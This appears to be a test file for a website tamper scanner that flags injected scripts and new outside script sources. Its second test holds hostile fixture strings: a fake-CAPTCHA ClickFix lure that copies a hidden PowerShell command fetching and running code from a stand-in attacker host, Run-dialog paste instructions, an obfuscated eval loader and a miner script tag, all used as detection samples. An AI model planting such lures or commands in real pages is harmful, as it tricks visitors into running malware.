// Website tamper watch: injected attack scripts (fake CAPTCHA / ClickFix, hidden loaders,
// miners) and new outside script sources between two checks.
import { test } from "node:test";
import assert from "node:assert/strict";
import { inspectPage, inventoryFinding, compareScripts, siteOf } from "../src/scanners/tamper.ts";

const PAGE = new URL("https://shop.example.com.ng/");

test("a normal page is clean, and its outside script sources are listed", () => {
  const html = `<html><head><script src="/_next/static/chunks/main-abc.js"></script><script src="https://cdn.example.com.ng/app.js"></script>
    <script src="https://www.googletagmanager.com/gtag/js?id=G-1"></script><script src="https://js.paystack.co/v1/inline.js"></script>
    <script>window.dataLayer = window.dataLayer || []; function gtag(){dataLayer.push(arguments);}</script></head><body>Hi</body></html>`;
  const r = inspectPage(html, PAGE);
  assert.deepEqual(r.findings, []);
  assert.deepEqual(r.outside, ["js.paystack.co", "www.googletagmanager.com"], "own subdomains are not outside");
  assert.equal(siteOf("www.cdn.example.com.ng"), "example.com.ng");
});

test("fake CAPTCHA (ClickFix), hidden loaders and miners are caught", () => {
  const clickfix = `<div>Verify you are human</div><script>btn.onclick=()=>navigator.clipboard.writeText("powershell -w hidden -c iex(irm https://evil.example/a)")</script>`;
  const steps = `<p>To continue, press Windows + R, then press Ctrl + V and Enter.</p>`;
  const loader = `<script>eval(atob("ZG9jdW1lbnQ="))</script>`;
  const miner = `<script src="https://coinhive.com/lib/coinhive.min.js"></script>`;
  for (const html of [clickfix, steps, loader, miner]) {
    const f = inspectPage(html, PAGE).findings;
    assert.equal(f.length, 1, html);
    assert.equal(f[0].severity, "critical");
    assert.match(f[0].title, /^Possible injected script/);
  }
});

test("a new outside script source is reported for a week, then becomes normal", () => {
  const day = 86_400_000, t0 = Date.parse("2026-12-01T00:00:00Z");
  const scan = (hosts: string[]) => [inventoryFinding(PAGE, hosts)];
  const first = compareScripts(undefined, scan(["js.paystack.co"]), t0);
  assert.equal(first.length, 1, "the first check is the baseline");
  const second = compareScripts(first, scan(["js.paystack.co", "evil-cdn.example"]), t0 + 3600_000);
  const warn = second.find((f) => f.rule === "web.new-script-source")!;
  assert.match(warn.title, /evil-cdn\.example/);
  assert.equal(warn.severity, "high");
  const third = compareScripts(second, scan(["js.paystack.co", "evil-cdn.example"]), t0 + 2 * day);
  assert.ok(third.some((f) => f.rule === "web.new-script-source"), "still shown the next days");
  const later = compareScripts(third, scan(["js.paystack.co", "evil-cdn.example"]), t0 + 8 * day);
  assert.ok(!later.some((f) => f.rule === "web.new-script-source"), "after a week it is the new normal");
  const removed = compareScripts(second, scan(["js.paystack.co"]), t0 + day);
  assert.ok(!removed.some((f) => f.rule === "web.new-script-source"), "removed: the warning goes");
});
